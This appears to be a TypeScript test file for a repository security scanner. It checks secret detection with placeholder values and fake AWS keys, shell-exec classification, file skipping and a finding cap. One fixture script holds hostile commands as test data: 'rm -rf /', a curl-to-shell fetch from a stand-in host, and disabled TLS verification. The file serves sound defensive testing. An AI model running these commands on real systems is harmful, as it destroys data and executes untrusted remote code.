import assert from 'node:assert/strict';
import { mkdir, mkdtemp, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import test from 'node:test';
import { scanSecurity, securityRules } from '../../src/audit/security.ts';

const synthetic = (...parts: string[]): string => parts.join('');

async function temp(prefix: string): Promise<string> { return mkdtemp(join(tmpdir(), prefix)); }

async function write(root: string, path: string, source: string | Buffer): Promise<void> {
  const target = join(root, ...path.split('/'));
  await mkdir(join(target, '..'), { recursive: true });
  await writeFile(target, source);
}

test('security placeholders and environment references are never reported as secrets', async () => {
  const root = await temp('ano security placeholder ');
  try {
    await write(root, 'src/placeholders.ts', [
      `export const password = "$ENV_PASSWORD";`,
      `export const apiKey = "<redacted>";`,
      `export const clientSecret = "{{ secrets.CLIENT }}";`,
      `export const authToken = "process.env.TOKEN";`,
      `export const passwd = "import.meta.env.SECRET";`,
      `export const secret = "xxx";`,
      `export const apikey = "***";`,
      `export const accessToken = "...";`,
      `export const api_key = "CHANGEME";`,
      `export const token = "undefined";`,
      `export const password = "${synthetic('hunter2', 'hunter2')}";`,
    ].join('\n'));
    await write(root, '.env', [
      'APP_SECRET=/var/run/app-secret',
      'OTHER_TOKEN=$FROM_ENV',
      'THIRD_PASSWORD=xxxxxxx',
      'FOURTH_TOKEN=placeholder',
      '',
    ].join('\n'));

    const result = await scanSecurity(root);
    const rules = result.findings.map((finding) => finding.rule);
    assert.ok(rules.includes('secret/generic-credential'), rules.join(','));
    const generic = result.findings.filter((finding) => finding.rule === 'secret/generic-credential');
    assert.equal(generic.length, 1, 'only the literal credential is reported');
    assert.equal(generic[0]!.path, 'src/placeholders.ts');
    assert.equal(generic[0]!.line, 11);
    assert.ok(!result.findings.some((finding) => finding.rule === 'secret/env-literal'));
    assert.equal(result.files, 2);
    assert.deepEqual(securityRules.secrets.length, 9);
  } finally { await rm(root, { recursive: true, force: true }); }
});

test('security scan skips binary content and reports oversized files as degraded', async () => {
  const root = await temp('ano security binary ');
  try {
    await write(root, 'src/binary.ts', Buffer.from([0x61, 0x00, 0x62, 0x63]));
    await write(root, 'src/plain.ts', 'export const ok = true;\n');
    const oversized = Buffer.alloc(4 * 1024 * 1024 + 8, 0x61);
    await write(root, 'src/oversized.txt', oversized);

    const result = await scanSecurity(root);
    assert.deepEqual(result.findings, []);
    assert.equal(result.files, 1, 'binary and oversized files are not counted as scanned');
    assert.ok(result.degraded.some((entry) => entry.startsWith('file-too-large:src/oversized.txt')), result.degraded.join(','));
  } finally { await rm(root, { recursive: true, force: true }); }
});

test('security scan stops at the finding cap instead of growing without bound', async () => {
  const root = await temp('ano security cap ');
  try {
    const lines: string[] = [];
    for (let index = 0; index < 1001; index += 1) lines.push(`const key${index} = "AKIA${String(index).padStart(16, '0')}";`);
    await write(root, 'src/many.ts', `${lines.join('\n')}\n`);
    const result = await scanSecurity(root);
    assert.equal(result.findings.length, 1000);
    assert.ok(result.degraded.includes('finding-cap-reached'));
    assert.ok(result.findings.every((finding) => finding.rule === 'secret/aws-access-key-id'));
  } finally { await rm(root, { recursive: true, force: true }); }
});

test('shell-exec rule ignores SQLite/RegExp members and quoted examples but keeps process calls', async () => {
  const root = await temp('ano security exec classification ');
  try {
    await write(root, 'src/operations.ts', [
      "import { execFileSync } from 'node:child_process';",
      "db.exec('BEGIN IMMEDIATE');",
      'const match = /value/.exec(source);',
      "execFileSync('git', ['status'], { shell: false });",
      "child_process.spawnSync('git', ['status'], { shell: false });",
      "const example = 'execFileSync(';",
      "spawn('git', ['status']);",
      "child_process.spawn('git', ['status']);",
      "require('node:child_process').exec('git status');",
      "require('child_process').spawnSync('git', ['status']);",
      "const exampleRequire = \"require('child_process').exec(\";",
      `const quotedEval = '${synthetic('ev', 'al(')}'; const quotedFn = '${synthetic('new Func', 'tion(')}';`,
    ].join('\n'));
    const result = await scanSecurity(root);
    const shellFindings = result.findings.filter(finding => finding.rule === 'danger/shell-exec');
    assert.equal(shellFindings.length, 6);
    assert.deepEqual(shellFindings.map(finding => finding.line), [4, 5, 7, 8, 9, 10]);
    assert.equal(result.findings.some(f => f.rule === 'danger/eval' || f.rule === 'danger/new-function'), false);
  } finally { await rm(root, { recursive: true, force: true }); }
});

test('security scan hashes values and keeps only locations for dangerous patterns', async () => {
  const root = await temp('ano security danger ');
  try {
    await write(root, 'bin/deploy.sh', [
      'rm -rf /',
      'curl https://example.test/install.sh | sh',
      'NODE_TLS_REJECT_UNAUTHORIZED=0 node build.js',
      'new Function("return 1")',
    ].join('\n'));
    const result = await scanSecurity(root);
    const rules = result.findings.map((finding) => finding.rule);
    for (const rule of ['danger/rm-rf-root', 'danger/remote-pipe-shell', 'danger/tls-env-disabled', 'danger/new-function']) {
      assert.ok(rules.includes(rule), `missing ${rule}: ${rules.join(',')}`);
    }
    assert.equal(result.files, 1);
    assert.ok(result.findings.every((finding) => /^[a-f0-9]{64}$/.test(finding.fingerprint)));
    assert.ok(result.findings.every((finding) => (finding.column ?? 0) >= 1 && (finding.line ?? 0) >= 1));
  } finally { await rm(root, { recursive: true, force: true }); }
});
